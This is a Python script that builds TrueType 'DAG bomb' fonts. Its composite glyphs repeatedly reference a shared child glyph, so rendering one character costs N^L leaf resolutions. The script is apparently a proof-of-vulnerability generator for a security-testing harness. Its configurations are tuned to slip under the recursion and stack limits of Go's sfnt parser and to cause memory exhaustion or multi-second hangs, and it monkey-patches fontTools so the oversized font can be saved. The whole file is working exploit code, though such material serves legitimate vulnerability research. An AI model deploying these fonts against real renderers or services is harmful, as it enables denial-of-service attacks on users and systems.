"""
TTF shared-node DAG bomb: N^L leaf resolutions from a single composite chain.

Structure:
  glyph 0 (.notdef):  empty
  glyph 1 (leaf):     simple square (4 points)
  glyph 2 (level1):   composite → leaf × N  (N refs to same child)
  glyph 3 (level2):   composite → level1 × N
  ...
  glyph L+1 (levelL): composite → level(L-1) × N   ← top glyph (codepoint 'A')

Total leaf resolutions = N^L.  Stack depth = L (linear), not exponential.
→ Bypasses stack-overflow guards; causes OOM or multi-second hang in renderers.

Referencing the same child glyph multiple times in a composite is valid per the
OpenType spec (used for stacked diacritics). No cycle, so cycle-detection guards
never fire.

fontTools computes maxp.maxCompositePoints by expanding the full composite tree,
which also runs in O(N^L) time. For large N^L the value also overflows uint16
(max 65535). We monkey-patch maxp.compile to clamp composite fields after
fontTools computes them, allowing the file to be written.
"""
from fontTools.fontBuilder import FontBuilder
from fontTools.pens.ttGlyphPen import TTGlyphPen
from fontTools.ttLib.tables._g_l_y_f import Glyph as TTGlyph, GlyphComponent
import fontTools.ttLib.tables._g_l_y_f as glyf_mod
from fontTools.ttLib.tables import _m_a_x_p as maxp_mod
from fontTools.misc import sstruct
import os

# Patch maxp.compile to clamp composite fields that overflow uint16
_orig_maxp_compile = maxp_mod.table__m_a_x_p.compile

def _clamped_maxp_compile(self, ttFont):
    if 'glyf' in ttFont and ttFont.isLoaded('glyf') and ttFont.recalcBBoxes:
        self.recalc(ttFont)
    for attr in ('maxCompositePoints', 'maxCompositeContours'):
        if getattr(self, attr, 0) > 65535:
            setattr(self, attr, 65535)
    self.numGlyphs = len(ttFont.getGlyphOrder())
    if self.tableVersion != 0x00005000:
        self.tableVersion = 0x00010000
    data = sstruct.pack(maxp_mod.maxpFormat_0_5, self)
    if self.tableVersion == 0x00010000:
        data = data + sstruct.pack(maxp_mod.maxpFormat_1_0_add, self)
    return data

maxp_mod.table__m_a_x_p.compile = _clamped_maxp_compile


def build_dag_ttf(N, L, output_path):
    names = ['.notdef', 'leaf'] + [f'level{i}' for i in range(1, L + 1)]
    top   = names[-1]

    fb = FontBuilder(1000, isTTF=True)
    fb.setupGlyphOrder(names)
    fb.setupCharacterMap({0x0041: top, 0x0042: 'leaf'})
    fb.setupHorizontalMetrics({n: (1000, 0) for n in names})

    glyphs = {}

    # .notdef: empty
    g_notdef = TTGlyph()
    g_notdef.numberOfContours = 0
    g_notdef.coordinates = glyf_mod.GlyphCoordinates([])
    g_notdef.flags = []
    g_notdef.endPtsOfContours = []
    g_notdef.xMin = g_notdef.yMin = g_notdef.xMax = g_notdef.yMax = 0
    glyphs['.notdef'] = g_notdef

    # leaf: simple square (4 points → 5 path commands in opentype.js, 5 in fontkit)
    pen = TTGlyphPen(None)
    pen.moveTo((0, 0))
    pen.lineTo((200, 0))
    pen.lineTo((200, 200))
    pen.lineTo((0, 200))
    pen.closePath()
    glyphs['leaf'] = pen.glyph()

    # composite levels: each references its child N times at x offsets 0,10,20,...
    for lvl in range(1, L + 1):
        child = 'leaf' if lvl == 1 else f'level{lvl - 1}'
        g = TTGlyph()
        g.numberOfContours = -1
        g.components = []
        for i in range(N):
            comp = GlyphComponent()
            comp.glyphName = child
            comp.flags = 0
            comp.x = i * 10
            comp.y = 0
            g.components.append(comp)
        g.xMin, g.yMin = 0, 0
        g.xMax = 200 + (N - 1) * 10
        g.yMax = 200
        glyphs[f'level{lvl}'] = g

    fb.setupGlyf(glyphs, calcGlyphBounds=False)
    fb.font['glyf']['.notdef'].xMin = 0
    fb.font['glyf']['.notdef'].yMin = 0
    fb.font['glyf']['.notdef'].xMax = 0
    fb.font['glyf']['.notdef'].yMax = 0

    fb.setupHorizontalHeader(ascent=800, descent=-200)
    fb.setupNameTable({'familyName': f'DagBomb-N{N}L{L}', 'styleName': 'Regular'})
    fb.setupOS2(sTypoAscender=800, sTypoDescender=-200, sTypoLineGap=0,
                usWinAscent=800, usWinDescent=200)
    fb.setupPost()
    fb.setupHead(unitsPerEm=1000)

    fb.font.save(output_path)
    leaf_calls = N ** L
    size = os.path.getsize(output_path)
    print(f'N={N:3d}, L={L}: {leaf_calls:>15,} leaf calls  {size:>6} B  {output_path}')
    return leaf_calls



# Configs chosen against x/image/font/sfnt's own limits: maxCompoundRecursionDepth=8
# and maxCompoundStackSize=64, where the stack is shared across the whole descent.
# Feasible iff L < 8 and N*L <= 64. Work is N^L.
configs = [
    (2, 7), (4, 7), (6, 7), (7, 7), (8, 7), (9, 7),
    (9, 3), (9, 4), (9, 5), (9, 6),
    (20, 5),   # N*L=100 > 64: should be rejected by the stack guard
]
# ../input relative to THIS FILE, not to the caller's cwd, so the payloads land in
# the instance's input/ whether this is run from pov/ or from the instance root.
INPUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'input')
os.makedirs(INPUT, exist_ok=True)

print(f'{"N":>5}  {"L":>3}  {"Leaf calls":>18}  {"Bytes":>8}  File')
print('-' * 75)
for N, L in configs:
    build_dag_ttf(N, L, os.path.join(INPUT, f'dag_N{N}_L{L}.ttf'))
